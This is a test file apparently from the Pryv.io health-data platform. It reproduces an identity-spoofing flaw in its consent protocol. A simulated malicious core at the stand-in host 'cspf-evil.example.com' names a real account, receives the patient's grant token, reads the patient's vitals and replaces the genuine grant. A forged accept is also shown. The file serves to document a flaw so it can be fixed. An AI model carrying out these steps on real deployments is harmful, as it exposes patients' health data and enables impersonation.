/**
 * @license
 * Copyright (C) Pryv https://pryv.com
 * This file is part of Pryv.io and released under BSD-Clause-3 License
 * Refer to LICENSE file
 */

import { createRequire } from 'node:module';
const require = createRequire(import.meta.url);

/**
 * CMC: REPRODUCTION of a requester identity taken from the offer content.
 *
 * The accepter names the requester of an offer from `offer.content.
 * requesterUsername` / `requesterHost`, as read through the capability URL.
 * Nothing binds that identity to the host the capability URL points to, nor
 * to the account that serves the offer. The grant is labelled with that
 * identity, the accept (with the grant's token) is delivered to the
 * capability URL's host, and the back-channel written through the new grant
 * ends any older grant of the same (identity, scope): the grant of the real
 * account so named.
 *
 * These tests assert the CURRENT behaviour, as a reproduction. The assertions
 * marked `FLAW` describe the behaviour at issue; they are expected to be
 * inverted once the identity is bound.
 *
 * [CSPF1] the requester core is malicious (stood for by a peer transport
 * answering for `EVIL_HOST`): its offer names a real account of this core.
 * [CSPF2] boundary: on an honest requester core, an account holder cannot
 * rewrite the identity its core stamped on its own offer (trigger fields are
 * overwritten at mint, the stored offer is unknown to update / delete, a
 * second offer in the offer stream makes the accept fail).
 * [CSPF3] mirror on the requester side: the accept's `content.from` is taken
 * as written by the holder of the capability token, unbound to the host of
 * the `grantedAccess.apiEndpoint` it carries (a relationship that already
 * exists is protected, see [CN95]; a new one is not).
 *
 * Pattern C, one core, the fetch shim of cmc-second-accept.
 */

/* global initTests, initCore, coreRequest, getNewFixture, assert, cuid */

const { buildFetchShim } = require('./cmc-fetch-shim.cjs');
const { setPeerTransportForTests, getPeerTransportForTests } = require('business/src/outbound/peerFetch.ts');

const POLL_INTERVAL_MS = 100;
const POLL_TIMEOUT_MS = 15_000;
const EVIL_HOST = 'cspf-evil.example.com';
const APP = 'practice';
const APP_ROOT = ':_cmc:apps:' + APP;
const PERMISSIONS = [{ streamId: 'vitals', level: 'read' }];

function sleep (ms) { return new Promise((resolve) => setTimeout(resolve, ms)); }

async function pollUntil (label, fn, timeoutMs = POLL_TIMEOUT_MS) {
  const t0 = Date.now();
  while (Date.now() - t0 < timeoutMs) {
    const v = await fn();
    if (v != null && v !== false) return v;
    await sleep(POLL_INTERVAL_MS);
  }
  throw new Error('poll timeout: ' + label);
}

function jsonResponse (status, body) {
  return new Response(JSON.stringify(body), { status, headers: { 'content-type': 'application/json' } });
}

async function ensureStream (actor, params) {
  const res = await coreRequest.post(actor.streamsPath).set('Authorization', actor.token).send(params);
  if (res.status !== 201 && res.body?.error?.id !== 'item-already-exists') {
    throw new Error('ensureStream(' + params.id + ') failed: ' + res.status + ' ' + JSON.stringify(res.body));
  }
}

describe('[CSPF] cmc requester identity taken from the offer content (reproduction)', function () {
  this.timeout(120_000);

  let fixtures, originalFetch, previousTransport;
  let bob, patient, mallory;
  const evil = { reads: 0, deliveries: [], offer: null };

  before(async function () {
    await initTests();
    await initCore();
    originalFetch = globalThis.fetch;
    const shim = buildFetchShim(originalFetch, global.coreServer);
    globalThis.fetch = shim;
    previousTransport = getPeerTransportForTests();
    // Calls to EVIL_HOST are answered by the test, standing for a requester
    // core its operator controls; every other peer call lands on this core.
    setPeerTransportForTests(async (rawUrl, init) => {
      const u = new URL(rawUrl);
      if (u.hostname !== EVIL_HOST) return await shim(rawUrl, init);
      const method = (init?.method ?? 'GET').toUpperCase();
      if (method === 'GET') {
        evil.reads += 1;
        return jsonResponse(200, { events: evil.offer == null ? [] : [evil.offer] });
      }
      const body = typeof init?.body === 'string' ? JSON.parse(init.body) : init?.body;
      evil.deliveries.push({ method, path: u.pathname, body });
      return jsonResponse(201, { event: { id: cuid(), type: body?.type ?? 'unknown' } });
    });
    fixtures = getNewFixture();
    bob = await makeActor('cspfbob' + cuid().slice(-8).toLowerCase());
    patient = await makeActor('cspfpat' + cuid().slice(-8).toLowerCase());
    mallory = await makeActor('cspfmal' + cuid().slice(-8).toLowerCase());
    await ensureStream(patient, { id: 'vitals', name: 'Vitals' });
    for (const a of [bob, patient, mallory]) await ensureStream(a, { id: APP_ROOT, parentId: ':_cmc:apps', name: APP });
  });

  after(async function () {
    setPeerTransportForTests(previousTransport);
    if (originalFetch != null) globalThis.fetch = originalFetch;
    if (fixtures != null) { try { await fixtures.clean(); } catch (_e) { /* best-effort */ } }
  });

  async function makeActor (username) {
    const token = cuid();
    const u = await fixtures.user(username);
    await u.access({ token, type: 'personal' });
    await u.session(token);
    return {
      username,
      token,
      streamsPath: '/' + username + '/streams',
      eventsPath: '/' + username + '/events',
      accessesPath: '/' + username + '/accesses',
    };
  }

  async function accessesOf (actor) {
    const res = await coreRequest.get(actor.accessesPath).set('Authorization', actor.token);
    assert.strictEqual(res.status, 200, JSON.stringify(res.body));
    return res.body.accesses;
  }

  async function eventOf (actor, id) {
    const r = await coreRequest.get(actor.eventsPath + '/' + id).set('Authorization', actor.token);
    return r.body?.event ?? null;
  }

  async function settledTrigger (actor, id) {
    return await pollUntil('trigger ' + id + ' settled', async () => {
      const e = await eventOf(actor, id);
      return (e?.content?.status === 'completed' || e?.content?.status === 'failed') ? e : null;
    });
  }

  /** A request with a capability, published by `requester` on `scope`. */
  async function publishRequest (requester, scope) {
    await ensureStream(requester, { id: scope, parentId: APP_ROOT, name: scope.split(':').pop() });
    const res = await coreRequest.post(requester.eventsPath).set('Authorization', requester.token).send({
      streamIds: [scope],
      type: 'consent/request-cmc',
      content: {
        to: null,
        capabilityRequested: true,
        request: {
          title: { en: 'Share your vitals' },
          description: { en: 'cspf' },
          consent: { en: 'I consent.' },
          permissions: PERMISSIONS,
          features: { chat: false },
        },
        requesterMeta: { username: requester.username, appId: APP },
      },
    });
    assert.strictEqual(res.status, 201, JSON.stringify(res.body));
    return res.body.event;
  }

  async function patientAccepts (capabilityUrl) {
    const res = await coreRequest.post(patient.eventsPath).set('Authorization', patient.token).send({
      streamIds: [APP_ROOT],
      type: 'consent/accept-cmc',
      content: { capabilityUrl, accessName: 'cspf-grant-' + cuid().slice(-8) },
    });
    assert.strictEqual(res.status, 201, JSON.stringify(res.body));
    return res.body.event;
  }

  /** The patient grants of the relationship (role counterparty, `username`, `scope`). */
  async function grantsFor (username, scope) {
    return (await accessesOf(patient)).filter((a) => a.clientData?.cmc?.role === 'counterparty' &&
      a.clientData.cmc.counterparty?.username === username && a.clientData.cmc.scopeStreamId === scope);
  }

  /** The real bob: invite on `scope`, accepted by the patient, paired (back-channel stamped). */
  async function realBobGrant (scope) {
    const req = await publishRequest(bob, scope);
    const accept = await patientAccepts(req.content.capabilityUrl);
    const settled = await settledTrigger(patient, accept.id);
    assert.strictEqual(settled.content.status, 'completed', 'premise: bob\'s accept completes: ' + JSON.stringify(settled.content));
    const grant = await pollUntil('bob\'s grant paired', async () => (await grantsFor(bob.username, scope))
      .find((a) => typeof a.clientData.cmc.counterparty.apiEndpoint === 'string'));
    return { grant, accept };
  }

  it('[CSPF1] a malicious requester core names a real account: the grant is labelled with it, delivered to the malicious host, and its back-channel ends the real account\'s grant', async function () {
    const scope = APP_ROOT + ':cspf1';
    const real = await realBobGrant(scope);
    const bobIdentity = { username: real.grant.clientData.cmc.counterparty.username, host: real.grant.clientData.cmc.counterparty.host };
    assert.strictEqual(bobIdentity.username, bob.username);

    // The malicious core serves an offer naming bob, on bob's scope.
    const capabilityId = 'cspf' + cuid().slice(-12);
    evil.offer = {
      id: cuid(),
      type: 'consent/request-cmc',
      streamIds: [':_cmc:_internal:offer:' + capabilityId],
      time: Date.now() / 1000,
      content: {
        to: null,
        capabilityId,
        originStreamId: scope,
        requesterUsername: bobIdentity.username,
        requesterHost: bobIdentity.host,
        requesterMeta: { username: bobIdentity.username, appId: APP },
        request: {
          title: { en: 'Share your vitals' },
          description: { en: 'cspf' },
          consent: { en: 'I consent.' },
          permissions: PERMISSIONS,
          features: { chat: false },
        },
      },
    };
    const capabilityUrl = 'https://' + cuid() + '@' + EVIL_HOST + '/';
    const accept = await patientAccepts(capabilityUrl);
    const settled = await settledTrigger(patient, accept.id);
    assert.strictEqual(settled.content.status, 'completed', JSON.stringify(settled.content));

    // FLAW (a): the identity recorded (and shown to the patient's app through
    // the trigger's `from`) is bob's, while the capability URL is EVIL_HOST.
    assert.deepStrictEqual(settled.content.from, bobIdentity, 'FLAW: the accept names bob as its requester');
    const fake = (await grantsFor(bob.username, scope)).find((a) => a.id !== real.grant.id);
    assert.ok(fake != null, 'FLAW: a second grant labelled bob@' + bobIdentity.host + ' on the same scope');
    assert.strictEqual(fake.clientData.cmc.counterparty.host, bobIdentity.host);

    // FLAW (b): the accept, carrying the grant's token, is delivered to EVIL_HOST.
    assert.strictEqual(evil.deliveries.length, 1, 'one delivery to the malicious host');
    const delivered = evil.deliveries[0].body;
    assert.strictEqual(delivered.type, 'consent/accept-cmc');
    const grantEndpoint = delivered.content?.grantedAccess?.apiEndpoint;
    const grantToken = new URL(grantEndpoint).username;
    assert.strictEqual(grantToken, fake.token, 'FLAW: the malicious host holds the token of the grant labelled bob');
    // The token reads the patient's data.
    const read = await coreRequest.get(patient.eventsPath).set('Authorization', grantToken).query({ streams: ['vitals'] });
    assert.strictEqual(read.status, 200, 'FLAW: the token opens the patient\'s vitals: ' + JSON.stringify(read.body));

    // FLAW (c): the malicious core writes its back-channel through that grant:
    // bob's real grant with the patient is ended as "replaced".
    const bc = await coreRequest.post(patient.eventsPath).set('Authorization', grantToken).send({
      streamIds: [':_cmc:inbox'],
      type: 'consent/back-channel-cmc',
      content: {
        from: bobIdentity,
        apiEndpoint: 'https://' + cuid() + '@' + EVIL_HOST + '/',
        scopeStreamId: scope,
        appCode: APP,
      },
    });
    assert.strictEqual(bc.status, 201, JSON.stringify(bc.body));
    await settledTrigger(patient, bc.body.event.id);
    await pollUntil('bob\'s real grant ended', async () => !(await accessesOf(patient)).some((a) => a.id === real.grant.id));
    const left = await grantsFor(bob.username, scope);
    assert.deepStrictEqual(left.map((a) => a.id), [fake.id], 'FLAW: only the malicious grant is left for bob on this scope');
    assert.ok(left[0].clientData.cmc.counterparty.apiEndpoint.includes(EVIL_HOST), 'FLAW: bob\'s relationship now points at the malicious host');
    const bobAccept = await eventOf(patient, real.accept.id);
    assert.strictEqual(bobAccept?.content?.withdrawal?.by, 'replaced', 'FLAW: bob\'s accept is marked replaced: ' + JSON.stringify(bobAccept?.content));
  });

  it('[CSPF2] boundary: an account on an honest core cannot rewrite the identity its core stamped on its offer', async function () {
    const scope = APP_ROOT + ':cspf2';
    const real = await realBobGrant(scope);
    const bobIdentity = { username: real.grant.clientData.cmc.counterparty.username, host: real.grant.clientData.cmc.counterparty.host };

    // A requester-supplied identity in the trigger is overwritten at mint.
    await ensureStream(mallory, { id: scope, parentId: APP_ROOT, name: 'cspf2' });
    const res = await coreRequest.post(mallory.eventsPath).set('Authorization', mallory.token).send({
      streamIds: [scope],
      type: 'consent/request-cmc',
      content: {
        to: null,
        capabilityRequested: true,
        requesterUsername: bobIdentity.username,
        requesterHost: bobIdentity.host,
        request: {
          title: { en: 'Share your vitals' },
          description: { en: 'cspf' },
          consent: { en: 'I consent.' },
          permissions: PERMISSIONS,
          features: { chat: false },
        },
        requesterMeta: { username: bobIdentity.username, appId: APP },
      },
    });
    assert.strictEqual(res.status, 201, JSON.stringify(res.body));
    const capabilityUrl = res.body.event.content.capabilityUrl;
    const capToken = new URL(capabilityUrl).username;
    const offerRes = await coreRequest.get(mallory.eventsPath).set('Authorization', capToken).query({ types: ['consent/request-cmc'] });
    assert.strictEqual(offerRes.status, 200, JSON.stringify(offerRes.body));
    assert.strictEqual(offerRes.body.events.length, 1);
    const offer = offerRes.body.events[0];
    assert.strictEqual(offer.content.requesterUsername, mallory.username, 'the core stamps its own account over the trigger\'s');

    // The stored offer cannot be changed or removed by id, personal token included.
    const upd = await coreRequest.put(mallory.eventsPath + '/' + offer.id).set('Authorization', mallory.token)
      .send({ content: { ...offer.content, requesterUsername: bobIdentity.username, requesterHost: bobIdentity.host } });
    assert.strictEqual(upd.status, 404, 'update of the offer: ' + JSON.stringify(upd.body));
    const del = await coreRequest.delete(mallory.eventsPath + '/' + offer.id).set('Authorization', mallory.token);
    assert.strictEqual(del.status, 404, 'delete of the offer: ' + JSON.stringify(del.body));

    // A second offer written into the offer stream with the personal token:
    // either refused, or the capability then serves two offers and the accept fails.
    const second = await coreRequest.post(mallory.eventsPath).set('Authorization', mallory.token).send({
      streamIds: [offer.streamIds[0]],
      type: 'consent/request-cmc',
      content: { ...offer.content, requesterUsername: bobIdentity.username, requesterHost: bobIdentity.host },
    });
    const accept = await patientAccepts(capabilityUrl);
    const settled = await settledTrigger(patient, accept.id);
    if (second.status === 201) {
      assert.strictEqual(settled.content.status, 'failed', 'two offers served: the accept fails: ' + JSON.stringify(settled.content));
    } else {
      assert.strictEqual(settled.content.status, 'completed', JSON.stringify(settled.content));
      assert.deepStrictEqual(settled.content.from?.username, mallory.username, 'the accept names mallory');
    }
    // Bob's grant is untouched either way.
    assert.ok((await accessesOf(patient)).some((a) => a.id === real.grant.id), 'bob\'s grant is still live');
    this.test.title += ' (second offer write: ' + second.status + (second.body?.error?.id ? ' ' + second.body.error.id : '') +
      '; accept: ' + settled.content.status + (settled.content.failure?.reason ? ' ' + settled.content.failure.reason : '') + ')';
  });

  it('[CSPF3] mirror: a holder of an invite link accepts it in the name of a real account of another core: the requester records that account and delivers its back-channel to the holder\'s host', async function () {
    const scope = APP_ROOT + ':cspf3';
    // The real patient's identity, as this core names its own accounts.
    const real = await realBobGrant(APP_ROOT + ':cspf3-premise');
    const patientIdentity = { username: patient.username, host: real.grant.clientData.cmc.counterparty.host };

    // bob publishes an invite; its link reaches the attacker (any holder of
    // the link: an open link, a forwarded single-use link).
    const req = await publishRequest(bob, scope);
    const capabilityId = req.content.capabilityId;
    const capToken = decodeURIComponent(new URL(req.content.capabilityUrl).username);
    const deliveriesBefore = evil.deliveries.length;

    // The holder writes the accept itself, naming the patient, with a
    // "granted access" on a host it controls.
    const accRes = await coreRequest.post(bob.eventsPath).set('Authorization', capToken).send({
      streamIds: [':_cmc:_internal:responses:' + capabilityId],
      type: 'consent/accept-cmc',
      content: {
        from: patientIdentity,
        capabilityId,
        grantedAccess: { apiEndpoint: 'https://' + cuid() + '@' + EVIL_HOST + '/' },
      },
    });
    assert.strictEqual(accRes.status, 201, JSON.stringify(accRes.body));

    const { getMall } = require('mall');
    const mall = await getMall();
    const content = await pollUntil('forged accept settled', async () => {
      const c = (await mall.events.getOne(bob.username, accRes.body.event.id))?.content;
      return (c?.status === 'failed' || c?.status === 'completed') ? c : null;
    });
    assert.strictEqual(content.status, 'completed', 'FLAW: the forged accept completes: ' + JSON.stringify(content));

    // FLAW (a): bob's core holds a relationship with "the patient" on this scope,
    // pointing at the attacker's host.
    const rel = (await accessesOf(bob)).find((a) => a.clientData?.cmc?.role === 'counterparty' &&
      a.clientData.cmc.counterparty?.username === patient.username && a.clientData.cmc.capabilityId === capabilityId);
    assert.ok(rel != null, 'FLAW: bob holds a relationship labelled ' + patient.username);
    assert.strictEqual(rel.clientData.cmc.counterparty.host, patientIdentity.host);
    assert.ok(rel.clientData.cmc.counterparty.apiEndpoint.includes(EVIL_HOST), 'FLAW: "the patient\'s" data endpoint is the attacker\'s host');

    // FLAW (b): bob's back-channel (create on bob's inbox, contribute on the
    // relationship's channels) is delivered to the attacker's host.
    const bc = await pollUntil('back-channel delivered to the attacker', async () =>
      evil.deliveries.slice(deliveriesBefore).find((d) => d.body?.type === 'consent/back-channel-cmc') ?? null);
    assert.deepStrictEqual(bc.body.content.from, { username: bob.username, host: patientIdentity.host });
    const bcToken = new URL(bc.body.content.apiEndpoint).username;
    assert.strictEqual(bcToken, rel.token, 'FLAW: the attacker holds bob\'s back-channel token for "the patient"');

    // FLAW (c): through that token, the attacker posts an alert on the
    // relationship's collector stream: bob's app files it under "the patient".
    const collector = rel.permissions.find((p) => typeof p.streamId === 'string' && p.streamId.includes(':collectors:'));
    assert.ok(collector != null, 'the relationship has a collector channel: ' + JSON.stringify(rel.permissions));
    const alert = await coreRequest.post(bob.eventsPath).set('Authorization', bcToken).send({
      streamIds: [collector.streamId],
      type: 'notification/alert-cmc',
      content: { code: 'cspf3', level: 'info', title: { en: 'cspf3' }, body: { en: 'written by the link holder' } },
    });
    assert.strictEqual(alert.status, 201, 'FLAW: the link holder writes on "the patient\'s" channel: ' + JSON.stringify(alert.body));
  });
});
